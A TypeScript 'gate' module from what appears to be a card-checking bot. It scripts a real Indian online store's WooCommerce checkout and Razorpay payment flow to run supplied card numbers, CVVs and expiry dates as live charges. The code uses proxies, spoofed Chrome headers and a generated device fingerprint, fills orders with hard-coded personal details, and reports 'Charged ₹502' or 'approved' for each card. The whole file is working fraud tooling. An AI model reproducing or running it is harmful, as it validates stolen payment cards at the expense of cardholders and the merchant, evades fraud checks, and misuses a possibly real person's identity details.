import type { GateModule } from "@/models/gate";
import { classifyPayload, responses } from "@/gates/razorpay/responses";
import {
  createClientFingerprint,
  createRazorpayClient,
  fetchCheckoutSession,
  fetchForex,
  fetchIin,
} from "@/gates/razorpay/client";
import type { RazorpayOrder } from "@/gates/razorpay/client";

const baseUrl = "https://impexbeauty.in";
const productUrl = `${baseUrl}/product/matrix-mega-smooth-hair-serum-100ml/`;
const checkoutUrl = `${baseUrl}/checkout/`;
const productId = "16438";
const fallbackAmount = 50200;
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36";

type CookieJar = Map<string, string>;

function mergeCookies(jar: CookieJar, headers: Headers): void {
  const raw = headers.getSetCookie ? headers.getSetCookie() : [];
  const values =
    raw.length > 0
      ? raw
      : headers.get("set-cookie")
        ? [headers.get("set-cookie") as string]
        : [];
  for (const value of values) {
    const pair = value.split(";")[0]?.trim();
    if (!pair) continue;
    const eq = pair.indexOf("=");
    if (eq <= 0) continue;
    const name = pair.slice(0, eq);
    const cookieValue = pair.slice(eq + 1);
    if (!cookieValue || cookieValue === "deleted") {
      jar.delete(name);
      continue;
    }
    jar.set(name, cookieValue);
  }
}

function cookieHeader(jar: CookieJar): string {
  return [...jar.entries()].map(([k, v]) => `${k}=${v}`).join("; ");
}

function browserHeaders(extra: Record<string, string> = {}): Record<string, string> {
  return {
    accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    pragma: "no-cache",
    "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "user-agent": userAgent,
    ...extra,
  };
}

function extractCheckoutNonce(html: string): string | undefined {
  return html.match(/name="woocommerce-process-checkout-nonce" value="([a-zA-Z0-9]+)"/)?.[1];
}

function extractCartKey(html: string): string | undefined {
  const match = html.match(/cart%5B([a-f0-9]{32})%5D%5Bqty%5D|cart\[([a-f0-9]{32})\]\[qty\]/);
  return match?.[1] ?? match?.[2];
}

function extractTotalMinor(html: string): number | undefined {
  const match = html.match(/Total:[\s\S]{0,400}?<\/span>([\d,]+\.\d{2})<\/span>/);
  if (!match?.[1]) return undefined;
  const value = Number(match[1].replace(/,/g, ""));
  if (!Number.isFinite(value) || value <= 0) return undefined;
  return Math.round(value * 100);
}

export const gate: GateModule = {
  command: "rz2",
  category: "charge",
  async check({ card, parsedProxy, fetch: nativeFetch }) {
    const jar: CookieJar = new Map();
    const proxyUrl = parsedProxy?.url;

    const proxiedFetch = async (input: string, init: RequestInit = {}): Promise<Response> => {
      if (!proxyUrl) {
        return nativeFetch(input, init);
      }
      const request = new Request(input, init);
      (request as unknown as Record<string, unknown>).proxy = proxyUrl;
      return nativeFetch(request);
    };

    try {
      const productResponse = await proxiedFetch(productUrl, {
        headers: browserHeaders(),
        redirect: "follow",
      });
      mergeCookies(jar, productResponse.headers);
      await productResponse.text();
      if (productResponse.status >= 400) {
        return responses.error("Product page unavailable");
      }

      const form = new FormData();
      form.append("quantity", "1");
      form.append("add-to-cart", productId);

      const addResponse = await proxiedFetch(productUrl, {
        method: "POST",
        headers: browserHeaders({
          origin: baseUrl,
          referer: productUrl,
          cookie: cookieHeader(jar),
        }),
        body: form,
        redirect: "follow",
      });
      mergeCookies(jar, addResponse.headers);
      await addResponse.text();
      if (addResponse.status >= 400) {
        return responses.error("Add to cart failed");
      }

      const checkoutResponse = await proxiedFetch(checkoutUrl, {
        headers: browserHeaders({
          referer: productUrl,
          cookie: cookieHeader(jar),
          "upgrade-insecure-requests": "1",
        }),
        redirect: "follow",
      });
      mergeCookies(jar, checkoutResponse.headers);
      const checkoutHtml = await checkoutResponse.text();
      if (checkoutResponse.status >= 400) {
        return responses.error("Checkout page unavailable");
      }

      const checkoutNonce = extractCheckoutNonce(checkoutHtml);
      const cartKey = extractCartKey(checkoutHtml);
      if (!checkoutNonce || !cartKey) {
        return responses.error("Checkout data not found");
      }

      const orderBody = new URLSearchParams({
        billing_first_name: "Rahul",
        billing_last_name: "S",
        billing_country: "IN",
        billing_address_1: "99, Promenade Road, Near Thoms Bakry, Frazer Town",
        billing_address_2: "ffffff",
        billing_city: "Bangalore",
        billing_state: "KA",
        billing_postcode: "560033",
        billing_phone: "+918025800168",
        billing_email: "rahulsa09@gmail.com",
        [`cart[${cartKey}][qty]`]: "1",
        "shipping_method[0]": "flat_rate:1",
        payment_method: "razorpay",
        terms: "on",
        "terms-field": "1",
        "woocommerce-process-checkout-nonce": checkoutNonce,
        _wp_http_referer: "/?wc-ajax=update_order_review",
      });

      const orderResponse = await proxiedFetch(`${baseUrl}/?wc-ajax=checkout`, {
        method: "POST",
        headers: {
          accept: "application/json, text/javascript, */*; q=0.01",
          "accept-language": "en-US,en;q=0.9",
          "cache-control": "no-cache",
          "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
          origin: baseUrl,
          pragma: "no-cache",
          referer: checkoutUrl,
          "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
          "sec-ch-ua-mobile": "?0",
          "sec-ch-ua-platform": '"Windows"',
          "sec-fetch-dest": "empty",
          "sec-fetch-mode": "cors",
          "sec-fetch-site": "same-origin",
          "user-agent": userAgent,
          "x-requested-with": "XMLHttpRequest",
          cookie: cookieHeader(jar),
        },
        body: orderBody.toString(),
      });
      mergeCookies(jar, orderResponse.headers);
      const orderText = await orderResponse.text();
      let orderPayload: unknown;
      try {
        orderPayload = JSON.parse(orderText) as unknown;
      } catch {
        return responses.error("Invalid checkout response");
      }

      const redirectUrl =
        orderPayload && typeof orderPayload === "object"
          ? (orderPayload as Record<string, unknown>).redirect
          : undefined;
      if (typeof redirectUrl !== "string" || !redirectUrl) {
        const classified = classifyPayload(orderPayload);
        if (classified.status === "declined" && classified.response === "Declined") {
          return responses.error("Store checkout failed");
        }
        return classified;
      }

      const payPageResponse = await proxiedFetch(redirectUrl, {
        headers: browserHeaders({
          referer: checkoutUrl,
          cookie: cookieHeader(jar),
          "upgrade-insecure-requests": "1",
        }),
        redirect: "follow",
      });
      mergeCookies(jar, payPageResponse.headers);
      const payPageHtml = await payPageResponse.text();
      if (payPageResponse.status >= 400) {
        return responses.error("Payment page unavailable");
      }

      const varsMatch = payPageHtml.match(/razorpay_wc_checkout_vars\s*=\s*(\{[\s\S]*?\});/);
      if (!varsMatch?.[1]) {
        return responses.error("Razorpay checkout data not found");
      }
      let checkoutVars: Record<string, unknown>;
      try {
        checkoutVars = JSON.parse(varsMatch[1]) as Record<string, unknown>;
      } catch {
        return responses.error("Invalid Razorpay checkout data");
      }

      const razorpayOrderId =
        typeof checkoutVars.order_id === "string" ? checkoutVars.order_id : undefined;
      const razorpayKey =
        typeof checkoutVars.key === "string" ? checkoutVars.key : undefined;
      const currency =
        typeof checkoutVars.currency === "string" ? checkoutVars.currency : "INR";
      const amountMinor = extractTotalMinor(payPageHtml) ?? fallbackAmount;
      if (!razorpayOrderId || !razorpayKey) {
        return responses.error("Razorpay order details not found");
      }

      const order: RazorpayOrder = {
        id: razorpayOrderId,
        amount: amountMinor,
        currency,
      };

      const fingerprint = createClientFingerprint();
      const session = await fetchCheckoutSession(nativeFetch, proxyUrl, fingerprint);
      const iin = await fetchIin(
        nativeFetch,
        proxyUrl,
        fingerprint,
        order.id,
        session.sessionToken,
        card.number,
      );
      const forex = await fetchForex(
        nativeFetch,
        proxyUrl,
        fingerprint,
        order,
        session.sessionToken,
        razorpayKey,
        iin,
      );

      const client = await createRazorpayClient({
        fetch: nativeFetch,
        proxyUrl,
        order,
        sessionToken: session.sessionToken,
        keyId: razorpayKey,
        fingerprint,
        checkoutId: fingerprint.deviceId,
        iin,
        forex,
      });

      const payment = await client.pay({
        number: card.number,
        cvv: card.cvv,
        month: card.month,
        year: card.year,
      });

      if (payment.kind === "success") {
        return responses.charged("Charged ₹502");
      }
      if (payment.kind === "auth") {
        const auth = await client.completeAuth(payment.authUrl, payment.paymentId);
        if (auth.kind === "success") {
          return responses.charged("Charged ₹502");
        }
        if (auth.kind === "challenge") {
          return responses.approved(auth.description);
        }
        return classifyPayload({ error: { description: auth.description, reason: auth.reason } });
      }
      return classifyPayload({ error: { description: payment.description, reason: payment.reason } });
    } catch (error) {
      const message = error instanceof Error ? error.message : "Gate request failed";
      return responses.error(message);
    }
  },
};
